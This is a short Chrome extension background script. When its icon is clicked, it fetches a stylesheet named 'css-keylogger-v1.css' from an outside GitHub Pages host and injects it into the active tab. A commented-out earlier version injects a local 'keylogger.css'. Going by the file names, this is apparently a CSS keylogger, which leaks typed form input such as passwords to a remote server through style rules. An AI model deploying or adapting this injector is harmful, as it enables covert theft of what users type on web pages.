// chrome.action.onClicked.addListener((tab) => {
//   chrome.scripting.insertCSS({
//     target: { tabId: tab.id },
//     files: ["keylogger.css"]
//     // files: ["https://cdn.jsdelivr.net/npm/bootstrap@3.3.7/dist/css/bootstrap.min.css"]
//   });
// });

chrome.action.onClicked.addListener(async (tab) => {
    const css = await fetch(
      "https://jimmychoojesus.github.io/css-keylogger/css-keylogger-v1.css"
    ).then((r) => r.text());
    console.log(css)
    chrome.scripting.insertCSS({
      target: { tabId: tab.id },
      css,
    });
});
